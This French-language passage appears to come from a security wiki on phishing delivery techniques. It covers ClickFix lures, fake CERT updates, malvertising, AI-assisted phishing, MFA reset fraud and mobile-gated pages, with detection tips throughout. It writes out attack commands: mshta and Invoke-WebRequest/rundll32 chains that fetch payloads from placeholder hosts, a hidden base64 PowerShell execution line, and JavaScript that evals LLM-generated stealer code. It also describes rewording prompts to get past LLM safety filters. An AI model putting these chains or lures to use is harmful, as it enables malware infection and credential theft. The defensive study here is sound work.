### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix à partir de fausses pages de vérification et téléchargements LOLBAS à l’apparence d’archives
Certaines branches du TDS aboutissent à une fausse page de vérification (de type Cloudflare/IUAM) qui indique à la victime d’exécuter un binaire Windows de confiance tel que :<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` exécute le **HTA/VBScript au début de la réponse**, même si l’URL prétend pointer vers une archive `.7z` ; les données d’archive ajoutées peuvent n’être qu’un leurre.
- Les étapes suivantes continuent souvent à mentir sur le type de fichier (`.rtf` pour PowerShell, `.asar` pour Python, ZIP contenant des binaires complétés par du remplissage), puis passent au **mappage manuel de PE / à l’exécution en mémoire**.
- Si vous intervenez sur l’une de ces chaînes, préservez **le réseau et la mémoire dès la première exécution réussie** : les relectures ultérieures peuvent ne révéler qu’un chemin d’installation/SFX inoffensif, ou échouer parce que la diffusion de la charge utile ou de la clé était liée à la session TDS initiale.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Techniques de diffusion de DLL ClickFix (fausse mise à jour CERT)
* Leurre : avis CERT national cloné, doté d’un bouton **Mettre à jour** qui affiche des instructions de « correction » étape par étape. On indique aux victimes d’exécuter un script batch qui télécharge une DLL et la lance via `rundll32`.<sup>[[12]](#references)</sup>
* Chaîne batch typique observée :
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` dépose la charge utile dans `%TEMP%` ; une courte pause masque les variations du trafic réseau, puis `rundll32` appelle le point d’entrée exporté (`notepad`).
* La DLL signale l’identité de l’hôte et interroge le C2 toutes les quelques minutes. Les tâches à distance arrivent sous forme de **PowerShell encodé en base64** , exécuté en mode caché et avec un contournement de stratégie :
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Cela préserve la flexibilité du C2 (le serveur peut remplacer les tâches sans mettre à jour la DLL) et masque les fenêtres de console. Recherchez les processus PowerShell enfants de `rundll32.exe` qui utilisent ensemble `-WindowStyle Hidden`, `FromBase64String` et `Invoke-Expression`.
* Les défenseurs peuvent rechercher des rappels HTTP(S) de la forme `...page.php?tynor=<COMPUTER>sss<USER>` et des intervalles d’interrogation de 5 minutes après le chargement de la DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Publicité malveillante déclenchée à l’affichage via le RTB

Contrairement à un résultat de recherche sponsorisé, qui nécessite un clic, une publicité RTB peut charger du JavaScript tiers lorsque sa création s’affiche sur un site Web ou dans une application. Citizen Lab a observé des balises publicitaires appelant un serveur de décision distinct à l’aide d’identifiants publicitaires. La plupart des impressions ont reçu une réponse vide ; certaines impressions pouvaient recevoir du JavaScript. Une réponse inoffensive lors de la relecture ne permet donc pas d’établir que tous les visiteurs ont reçu le même contenu.<sup>[[14]](#references)</sup>

Il s’agit d’un **mécanisme de diffusion**, et non d’un exploit en soi : l’exécution de JavaScript dans un contexte de rendu publicitaire n’installe pas automatiquement un logiciel espion. L’exploit sous-jacent du navigateur ou du système d’exploitation n’a pas été divulgué ; une impression publicitaire ou une requête au serveur de décision ne constitue donc pas à elle seule une preuve d’infection. Pour l’aspect liaison des identifiants du ciblage RTB, voir [Modélisation des menaces et séparation des identités](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Opérations d’hameçonnage optimisées par l’IA
Les attaquants enchaînent désormais les **API de LLM et de clonage vocal** pour créer des leurres entièrement personnalisés et interagir en temps réel.

| Couche | Exemple d’utilisation par un acteur malveillant |
|-------|-----------------------------|
|Automatisation|Générer et envoyer plus de 100 000 e-mails / SMS avec des formulations aléatoires et des liens de suivi.|
|IA générative|Produire des e-mails *uniques* faisant référence à des opérations de fusion-acquisition publiques et à des plaisanteries internes vues sur les réseaux sociaux ; cloner la voix du PDG pour une arnaque par rappel téléphonique.|
|IA agentique|Enregistrer automatiquement des domaines, collecter des renseignements de sources ouvertes et rédiger les e-mails de l’étape suivante lorsqu’une victime clique sans fournir ses identifiants.|

**Défense :**  
• Ajouter des **bannières dynamiques** signalant les messages envoyés par une automatisation non fiable (à l’aide d’anomalies ARC/DKIM).  
• Déployer des **phrases de défi biométriques vocales** pour les demandes téléphoniques à haut risque.  
• Simuler en continu des leurres générés par l’IA dans les programmes de sensibilisation : les modèles statiques sont obsolètes.

Voir aussi – abus de la navigation agentique à des fins d’hameçonnage des identifiants :

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Voir aussi – abus des outils CLI locaux et de MCP par des agents IA (pour l’inventaire des secrets et la détection) :

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Assemblage à l’exécution de JavaScript d’hameçonnage assisté par LLM (génération de code dans le navigateur)

Les attaquants peuvent diffuser du HTML d’apparence inoffensive et **générer le voleur de données à l’exécution** en demandant du JavaScript à une **API LLM de confiance** , puis en l’exécutant dans le navigateur (par exemple avec `eval` ou de manière dynamique `<script>`).<sup>[[8]](#references)</sup>

1. **La requête comme technique d’obfuscation :** encoder les URL d’exfiltration et les chaînes Base64 dans la requête ; reformuler celle-ci de façon répétée pour contourner les filtres de sécurité et réduire les hallucinations.
2. **Appel d’API côté client :** au chargement, le JS appelle un LLM public (Gemini/DeepSeek/etc.) ou un proxy CDN ; seul l’appel à l’API et sa requête figurent dans le HTML statique.
3. **Assembler et exécuter :** concaténer la réponse et l’exécuter (avec un comportement polymorphe à chaque visite) :

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Hameçonnage/exfiltration :** le code généré personnalise le leurre (p. ex., analyse des jetons LogoKit) et envoie les identifiants au point de terminaison dissimulé dans l’invite.

**Caractéristiques d’évasion**
- Le trafic passe par des domaines LLM bien connus ou des proxys CDN réputés, parfois via des WebSockets vers un serveur principal.
- Aucune charge utile statique ; le JavaScript malveillant n’existe qu’après le rendu.
- Les générations non déterministes produisent des voleurs de données **uniques** à chaque session.

**Pistes de détection**
- Exécuter des environnements de test avec JavaScript activé ; signaler l’**`eval` à l’exécution/la création de scripts dynamiques à partir de réponses de LLM**.
- Rechercher les requêtes POST du front-end vers les API de LLM, immédiatement suivies d’un `eval`/`Function` sur le texte renvoyé.
- Déclencher une alerte en cas de domaines LLM non autorisés dans le trafic client, suivis d’envois POST d’identifiants.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Fatigue MFA / variante de bombardement de notifications push – réinitialisation forcée
Outre le bombardement classique de notifications push, les opérateurs **forcent simplement une nouvelle inscription MFA** pendant l’appel au service d’assistance, invalidant ainsi le jeton existant de l’utilisateur. Toute demande de connexion ultérieure semble légitime aux yeux de la victime.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Surveiller les événements AzureAD/AWS/Okta où **`deleteMFA` + `addMFA`** surviennent **à quelques minutes d’intervalle depuis la même adresse IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Détournement du presse-papiers / pastejacking

Les attaquants peuvent copier discrètement des commandes malveillantes dans le presse-papiers de la victime depuis une page Web compromise ou usurpant un nom de domaine, puis inciter l’utilisateur à les coller dans **Win + R**, **Win + X** ou une fenêtre de terminal, exécutant ainsi du code arbitraire sans téléchargement ni pièce jointe.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Hameçonnage mobile et distribution d’applications malveillantes (Android et iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Détournement de l’association d’appareils WhatsApp par ingénierie sociale au moyen d’un code QR
* Une page leurre (p. ex., un faux « canal » de ministère/CERT) affiche un code QR WhatsApp Web/Desktop et demande à la victime de le scanner, ajoutant discrètement l’attaquant comme **appareil associé**.<sup>[[12]](#references)</sup>
* L’attaquant accède immédiatement aux conversations et aux contacts jusqu’à la suppression de la session. Les victimes peuvent ensuite voir une notification indiquant qu’un « nouvel appareil a été associé » ; les défenseurs peuvent rechercher les événements inattendus d’association d’appareils survenant peu après des visites de pages QR non fiables.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Hameçonnage réservé aux mobiles pour échapper aux robots d’exploration et aux environnements de test
Les opérateurs conditionnent de plus en plus leurs flux d’hameçonnage à une simple vérification de l’appareil, afin que les robots d’exploration sur ordinateur n’atteignent jamais les pages finales. Un schéma courant consiste en un petit script qui vérifie la présence d’un DOM compatible avec les interactions tactiles et envoie le résultat à un point de terminaison du serveur ; les clients non mobiles reçoivent une erreur HTTP 500 (ou une page blanche), tandis que les utilisateurs mobiles accèdent à l’intégralité du flux.<sup>[[7]](#references)</sup>

Extrait client minimal (logique typique) :

```html
<script src="/static/detect_device.js"></script>
```

Logique de `detect_device.js` (simplifiée) :

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Comportement du serveur souvent observé :
- Définit un cookie de session lors du premier chargement.
- Accepte `POST /detect {"is_mobile":true|false}`.
- Renvoie une erreur 500 (ou un espace réservé) aux requêtes GET suivantes lorsque `is_mobile=false` ; ne diffuse du contenu d’hameçonnage que si `true`.

Pistes de recherche et heuristiques de détection :
- Requête urlscan : `filename:"detect_device.js" AND page.status:500`
- Télémétrie Web : séquence `GET /static/detect_device.js` → `POST /detect` → HTTP 500 pour les appareils non mobiles ; les parcours légitimes des victimes sur mobile renvoient une réponse 200, suivie de HTML/JS.
- Bloquez ou examinez attentivement les pages qui conditionnent le contenu exclusivement à `ontouchstart` ou à des vérifications similaires de l’appareil.

Conseils de défense :
- Exécutez les robots d’exploration avec des empreintes similaires à celles d’un mobile et JavaScript activé afin de révéler le contenu masqué.
- Déclenchez une alerte en cas de réponses 500 suspectes après `POST /detect` sur des domaines récemment enregistrés.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Vérifications de la caméra côté serveur lors de faux entretiens

Un portail de faux entretien peut présenter une panne de caméra comme une raison d’installer un prétendu pilote. Sur l’un de ces portails, le bouton « Démarrer » consultait le `driverStatus` fourni par le serveur du compte **avant** d’appeler `navigator.mediaDevices.getUserMedia()`. Lorsque le statut était à zéro, il ignorait la demande d’accès à la caméra, affichait un état de vérification pendant six secondes, puis présentait une erreur de compatibilité. La véritable demande d’accès à la caméra était réservée aux comptes indiqués comme ayant installé le pilote. La vidéo était facultative : l’échec servait d’appât, il ne constituait pas un prérequis technique.<sup>[[15]](#references)</sup>

L’erreur redirigeait les candidats vers une page de « configuration recommandée de VS Code ». Cette page sélectionnait un téléchargement adapté à la plateforme en fonction de l’agent utilisateur du navigateur et indiquait au candidat de l’exécuter localement ; le programme d’installation téléchargé récupérait et exécutait un chargeur Node. La simple ouverture de la page de la caméra ne l’exécutait pas. Le même processus de recrutement proposait également un projet à réaliser chez soi avec un [déclencheur de plugin Tailwind au moment de la compilation](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Générer des variantes de domaines utilisées dans des campagnes d’hameçonnage (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Détecter l’hameçonnage : outils et techniques (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Voler des identifiants et contourner l’authentification à deux facteurs avec noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Vol de sessions et contournement de l’authentification à deux facteurs avec EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Comment installer et configurer DKIM avec Postfix sur Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Rapport mondial 2025 de réponse aux incidents de Unit 42 – édition sur l’ingénierie sociale](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing furtif – infrastructure d’hameçonnage réservée aux mobiles et heuristiques (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [La prochaine frontière des attaques par assemblage à l’exécution : exploiter les LLM pour générer du JavaScript d’hameçonnage en temps réel](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Usurpation d’identité, détournement de clics et TDS : au cœur d’un écosystème de distribution de logiciels malveillants](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting de Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Détournement du trafic vers windows.com de Microsoft par inversion de bits (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [L’amour ? En réalité : une fausse application de rencontres utilisée comme leurre dans une campagne ciblée de logiciels espions au Pakistan](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [Indicateurs de compromission et échantillons de GhostChat d’ESET](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Révélation d’AdFection : comment Discover-Tech a transformé les publicités ciblées en vecteur de logiciels espions mercenaires sans clic](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Recherche sur la sécurité JFrog - Contagious Interview - À un entretien de l’infection](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research - Tout ce qui brille n’est pas de l’or](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
